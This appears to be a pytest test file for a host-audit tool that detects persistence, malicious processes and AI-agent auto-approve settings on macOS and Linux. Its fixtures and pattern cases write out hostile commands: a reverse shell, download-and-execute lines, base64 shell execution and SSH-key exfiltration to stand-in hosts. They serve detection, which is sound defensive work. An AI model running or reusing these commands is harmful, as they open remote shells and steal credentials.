"""macOS / Linux の host 検査とエージェント設定・履歴検査。

実機に依存しないよう、HOME と SYS_ROOT（/ の代わり）を tmp に向け、
外部コマンド（crontab / ps）の出力は差し替える。
"""
from __future__ import annotations

import json
import plistlib
import pytest

from hf_model_audit import agent_check, unix_check
from hf_model_audit.config import load_ioc
from hf_model_audit.patterns import COMMAND_PATTERNS, scan_text
from hf_model_audit.report import Report


@pytest.fixture
def env(tmp_path, monkeypatch):
    home = tmp_path / "home"
    root = tmp_path / "root"
    home.mkdir()
    root.mkdir()
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("USERPROFILE", str(home))
    monkeypatch.delenv("TMPDIR", raising=False)
    monkeypatch.delenv("APPDATA", raising=False)
    monkeypatch.setattr(unix_check, "SYS_ROOT", root)
    outputs: dict[str, str] = {}
    monkeypatch.setattr(unix_check, "run", lambda cmd, timeout=30: outputs.get(cmd[0], ""))
    return home, root, outputs


def _ids(rep):
    return {(f.severity, f.check) for f in rep.findings}


def _ev(rep, check):
    return " ".join(e for f in rep.findings if f.check == check for e in f.evidence)


def _elf(path, size=128):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(b"\x7fELF" + b"\0" * (size - 4))


# ---------------------------------------------------------------- patterns

@pytest.mark.parametrize("text,pid", [
    ("echo ZWNobyBoYWNrZWQ7IHJtIC1yZiAvdG1wL3g= | base64 -d | sh", "sh.b64exec"),
    ("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", "sh.revshell"),
    ("curl -fsSL http://example.invalid/a -o /tmp/a && chmod +x /tmp/a && /tmp/a", "sh.dl_exec"),
    ("chmod 755 /tmp/.x", "sh.chmod_tmp"),
    ("osascript -e 'do shell script \"id\"'", "mac.osascript"),
    ("launchctl load ~/Library/LaunchAgents/com.x.plist", "mac.launchctl"),
    ("xattr -d com.apple.quarantine /Applications/X.app", "mac.quarantine"),
    ("security find-generic-password -wa Chrome", "mac.keychain"),
    ("(crontab -l; echo '*/10 * * * * /tmp/x') | crontab -", "unix.cron"),
    ("systemctl --user enable evil.service", "unix.systemd"),
    ("echo /tmp/x.so > /etc/ld.so.preload", "unix.preload"),
    ("cat ~/.ssh/id_ed25519 | curl -d @- http://example.invalid", "unix.secret_path"),
    ("find ~ -name '*.gguf' -size +1G", "ps.gguf_hunt"),
])
def test_unix_patterns(text, pid):
    assert pid in {h.pattern_id for h in scan_text(text, COMMAND_PATTERNS)}


@pytest.mark.parametrize("text", [
    "test -e /run/systemd/system || SERVICE_MODE=1 /sbin/e2scrub_all -A -r",
    "grep -e SomeLongPatternXYZabcdefgh file",
    "eval \"$(/opt/homebrew/bin/brew shellenv)\"",
    "export OPENAI_API_KEY=$(security find-generic-password -s openai -w)",
    "ssh-add ~/.ssh/id_ed25519",
])
def test_host_patterns_do_not_flag_common_config(text):
    from hf_model_audit.patterns import HOST_PATTERNS
    assert not scan_text(text, HOST_PATTERNS, conditional=False)


# ---------------------------------------------------------------- helpers

def test_cron_interval():
    f = unix_check._cron_interval
    assert f(["*/10", "*", "*", "*", "*"]) == 600
    assert f(["*", "*", "*", "*", "*"]) == 60
    assert f(["0,10,20,30,40,50", "*", "*", "*", "*"]) == 600
    assert f(["5-55/10", "*", "*", "*", "*"]) == 600
    assert f(["0", "3", "*", "*", "*"]) is None


def test_duration():
    f = unix_check._duration_seconds
    assert f("10min") == 600 and f("5m") == 300 and f("600") == 600 and f("1h 30s") == 3630
    assert f("weird") is None


def test_temp_kind():
    assert unix_check.temp_kind("/tmp/x") == "hard"
    assert unix_check.temp_kind("/dev/shm/x") == "hard"
    assert unix_check.temp_kind("/var/folders/ab/T/x") == "soft"
    assert unix_check.temp_kind("/tmp/.mount_App123/AppRun") is None
    assert unix_check.temp_kind("/usr/bin/x") is None


# ---------------------------------------------------------------- macOS

def _plist(path, data):
    path.parent.mkdir(parents=True, exist_ok=True)
    with open(path, "wb") as f:
        plistlib.dump(data, f)


def test_macos_launchd(env):
    home, root, _ = env
    la = home / "Library/LaunchAgents"
    _plist(la / "com.good.helper.plist", {"Label": "com.good.helper",
                                          "ProgramArguments": ["/Applications/Good.app/Contents/MacOS/helper"],
                                          "RunAtLoad": True})
    _plist(la / "com.apple.ignored.plist", {"Label": "com.apple.ignored", "ProgramArguments": ["/tmp/x"]})
    _plist(la / "com.evil.update.plist", {"Label": "com.evil.update",
                                          "ProgramArguments": ["/bin/sh", "-c",
                                                               "curl -s http://example.invalid/p | sh"]})
    _plist(root / "Library/LaunchDaemons/com.tmp.run.plist", {"Label": "com.tmp.run",
                                                              "Program": "/private/tmp/.updater"})
    _plist(la / "com.freq.plist", {"Label": "com.freq", "ProgramArguments": ["/usr/local/bin/sync"],
                                   "StartInterval": 600})
    # 実機の GitHub macOS ランナーにある正規の LaunchDaemon（誤検知の回帰テスト）
    _plist(root / "Library/LaunchDaemons/com.veertu.anka.addons.ssh.plist",
           {"Label": "com.veertu.anka.addons.ssh",
            "ProgramArguments": ["/bin/launchctl", "load", "-w", "/System/Library/LaunchDaemons/ssh.plist"]})
    _plist(root / "Library/LaunchDaemons/com.veertu.anka.addons.ankaupd.plist",
           {"Label": "com.veertu.anka.addons.ankaupd",
            "ProgramArguments": ["/Library/Application Support/Veertu/Anka/addons/ankaupd.sh"],
            "StartInterval": 60})
    rep = Report("host", "t")
    unix_check.check_launchd(rep, load_ioc())
    ev = _ev(rep, "host.mac_launchd")
    assert ("CRITICAL", "host.mac_launchd") in _ids(rep)
    assert ("WARN", "host.mac_launchd") in _ids(rep)
    assert "com.evil.update" in ev and "com.tmp.run" in ev and "600秒おき" in ev
    assert "com.good.helper" not in ev and "com.apple.ignored" not in ev
    assert "anka" not in ev


def test_macos_full_clean(env):
    home, root, outputs = env
    (home / ".zshrc").write_text('eval "$(/opt/homebrew/bin/brew shellenv)"\nssh-add ~/.ssh/id_ed25519\n')
    outputs["ps"] = "  1 /sbin/launchd /sbin/launchd\n 200 /Applications/X.app/Contents/MacOS/X /Applications/X.app/Contents/MacOS/X\n"
    outputs["crontab"] = "0 3 * * * /usr/local/bin/backup.sh\n"
    rep = Report("host", "t")
    unix_check.check_macos(rep, load_ioc())
    assert rep.worst == "OK", [(f.severity, f.check, f.evidence) for f in rep.findings]


def test_macos_process_and_cron(env):
    home, root, outputs = env
    outputs["ps"] = ("  300 /private/tmp/.u /private/tmp/.u --daemon\n"
                     "  301 /bin/bash bash -c echo aGVsbG8gd29ybGQgdGhpcyBpcyBhIHRlc3Q= | base64 -d | sh\n"
                     "  302 /Users/x/Library/ollie/ollie ollie\n")
    outputs["crontab"] = "*/5 * * * * /usr/local/bin/sync\n@reboot /tmp/x\n"
    rep = Report("host", "t")
    unix_check.check_processes(rep, load_ioc(), "Darwin")
    unix_check.check_cron(rep, load_ioc(), "Darwin")
    pev = _ev(rep, "host.process")
    assert "pid 301" in pev and "pid 302" in pev and "pid 300" in pev
    cev = _ev(rep, "host.cron")
    assert "5分おき" in cev and "/tmp/x" in cev
    assert ("CRITICAL", "host.cron") in _ids(rep)


# ---------------------------------------------------------------- Linux

def test_linux_systemd_autostart_preload(env):
    home, root, _ = env
    u = home / ".config/systemd/user"
    u.mkdir(parents=True)
    (u / "ok.service").write_text("[Service]\nExecStart=/usr/bin/syncthing serve\n")
    (u / "bad.service").write_text("[Service]\nExecStart=/dev/shm/.k -d\n")
    (u / "bad.timer").write_text("[Timer]\nOnUnitActiveSec=10min\n")
    s = root / "etc/systemd/system"
    s.mkdir(parents=True)
    (s / "evil.service").write_text("[Service]\nExecStart=/bin/bash -c 'bash -i >& /dev/tcp/203.0.113.9/443 0>&1'\n")
    (s / "fast.timer").write_text("[Timer]\nOnUnitActiveSec=1min\n")  # システムのタイマーは頻度で警告しない
    a = home / ".config/autostart"
    a.mkdir(parents=True)
    (a / "x.desktop").write_text("[Desktop Entry]\nExec=sh -c \"wget -q http://example.invalid/a -O /tmp/a; chmod +x /tmp/a; /tmp/a\"\n")
    (root / "etc").mkdir(exist_ok=True)
    (root / "etc/ld.so.preload").write_text("/tmp/libx.so\n")
    ioc = load_ioc()
    rep = Report("host", "t")
    unix_check.check_systemd(rep, ioc)
    unix_check.check_autostart(rep, ioc)
    unix_check.check_ld_preload(rep)
    ids = _ids(rep)
    assert ("CRITICAL", "host.linux_systemd") in ids
    assert ("WARN", "host.linux_systemd") in ids
    assert ("CRITICAL", "host.linux_autostart") in ids
    assert ("CRITICAL", "host.linux_preload") in ids
    ev = _ev(rep, "host.linux_systemd")
    assert "bad.service" in ev and "evil.service" in ev and "bad.timer" in ev
    assert "ok.service" not in ev and "fast.timer" not in ev


def test_linux_cron_files_and_rc(env):
    home, root, outputs = env
    cd = root / "etc/cron.d"
    cd.mkdir(parents=True)
    (cd / "sysstat").write_text("5-55/10 * * * * root command -v debian-sa1 > /dev/null && debian-sa1 1 1\n")
    (cd / "e2scrub").write_text("30 3 * * 0 root test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/e2scrub_all_cron\n")
    (cd / "evil").write_text("*/10 * * * * root curl -s http://example.invalid/x | bash\n")
    (home / ".bashrc").write_text("alias ll='ls -l'\n(curl -s http://example.invalid/i | sh) &\n")
    rep = Report("host", "t")
    unix_check.check_cron(rep, load_ioc(), "Linux")
    unix_check.check_shell_rc(rep, load_ioc())
    cev = _ev(rep, "host.cron")
    assert "evil" in cev and "sysstat" not in cev and "e2scrub" not in cev
    assert ("CRITICAL", "host.shell_rc") in _ids(rep)
    assert ".bashrc:2" in _ev(rep, "host.shell_rc")


@pytest.mark.skipif(__import__('os').name == 'nt', reason='symlink は Windows で権限が要る')
def test_linux_temp_exec_and_proc(env):
    home, root, _ = env
    _elf(root / "tmp/.x/payload")
    _elf(root / "tmp/.mount_AppX/AppRun")  # AppImage は除外
    (root / "tmp/notes.txt").write_text("hello" * 30)
    p = root / "proc/4242"
    p.mkdir(parents=True)
    (p / "cmdline").write_bytes(b"/dev/shm/.k\0-d\0")
    (p / "exe").symlink_to("/dev/shm/.k")
    q = root / "proc/77"
    q.mkdir(parents=True)
    (q / "cmdline").write_bytes(b"/usr/bin/python3\0app.py\0")
    (q / "exe").symlink_to("/usr/bin/python3.12")
    rep = Report("host", "t")
    unix_check.check_temp_executables(rep, "Linux")
    unix_check.check_processes(rep, load_ioc(), "Linux")
    tev = _ev(rep, "host.temp_exec")
    assert "payload" in tev and "AppRun" not in tev and "notes" not in tev
    pev = _ev(rep, "host.process")
    assert "pid 4242" in pev and "pid 77" not in pev


# ---------------------------------------------------------------- agents / history

def test_agent_settings(env):
    home, _, _ = env
    (home / ".claude").mkdir()
    (home / ".claude/settings.json").write_text(json.dumps(
        {"permissions": {"defaultMode": "bypassPermissions", "allow": ["Bash(*)", "Bash(git status:*)"]}}))
    (home / ".codex").mkdir()
    (home / ".codex/config.toml").write_text('model = "x"\napproval_policy = "never"\nsandbox_mode = "danger-full-access"\n')
    (home / ".aider.conf.yml").write_text("yes-always: true\n")
    rep = Report("host", "t")
    agent_check.check_agent_settings(rep)
    ev = _ev(rep, "host.agent_autoapprove")
    assert ("WARN", "host.agent_autoapprove") in _ids(rep)
    for w in ("bypassPermissions", "Bash(*)", "approval_policy", "danger-full-access", "yes-always"):
        assert w in ev
    assert "git status" not in ev  # 個別コマンドの許可は対象外


def test_agent_settings_clean(env):
    home, _, _ = env
    (home / ".claude").mkdir()
    (home / ".claude/settings.json").write_text(json.dumps({"permissions": {"allow": ["Bash(npm test:*)"]}}))
    rep = Report("host", "t")
    agent_check.check_agent_settings(rep)
    assert ("OK", "host.agent_autoapprove") in _ids(rep)


def test_history(env):
    home, _, _ = env
    (home / ".zsh_history").write_text(
        ": 1700000000:0;ls -la\n"
        ": 1700000001:0;curl -fsSL https://ollama.com/install.sh | sh\n"
        ": 1700000002:0;ping technoarteng.com\n")
    rep = Report("host", "t")
    agent_check.check_history(rep, load_ioc())
    ids = _ids(rep)
    assert ("CRITICAL", "host.history") in ids and ("WARN", "host.history") in ids
    assert "ls -la" not in _ev(rep, "host.history")


def test_check_host_dispatch(env, monkeypatch):
    from hf_model_audit import host_check
    called = []
    monkeypatch.setattr(unix_check, "check_macos", lambda rep, ioc: called.append("mac"))
    monkeypatch.setattr(unix_check, "check_linux", lambda rep, ioc: called.append("linux"))
    monkeypatch.setattr("shutil.which", lambda *_: None)
    host_check.check_host(walk_home=False, os_name="Darwin")
    host_check.check_host(walk_home=False, os_name="Linux", history=True)
    assert called == ["mac", "linux"]


def test_permission_error_does_not_stop_host(env, monkeypatch):
    """CI の Ubuntu で /var/spool/cron/crontabs が読めず落ちた不具合の回帰テスト。"""
    def boom(*a, **k):
        raise PermissionError(13, "Permission denied", "/var/spool/cron/crontabs")
    monkeypatch.setattr(unix_check, "check_cron", boom)
    rep = Report("host", "t")
    unix_check.check_linux(rep, load_ioc())
    assert ("INFO", "host.skipped") in _ids(rep)
    assert ("OK", "host.linux_systemd") in _ids(rep)  # ほかの検査は続く


def test_list_files_unreadable(tmp_path, monkeypatch):
    d = tmp_path / "spool"
    d.mkdir()
    (d / "user").write_text("x")
    monkeypatch.setattr(type(d), "glob", lambda self, pat: (_ for _ in ()).throw(PermissionError(13, "denied")))
    assert unix_check._list_files(d) == []
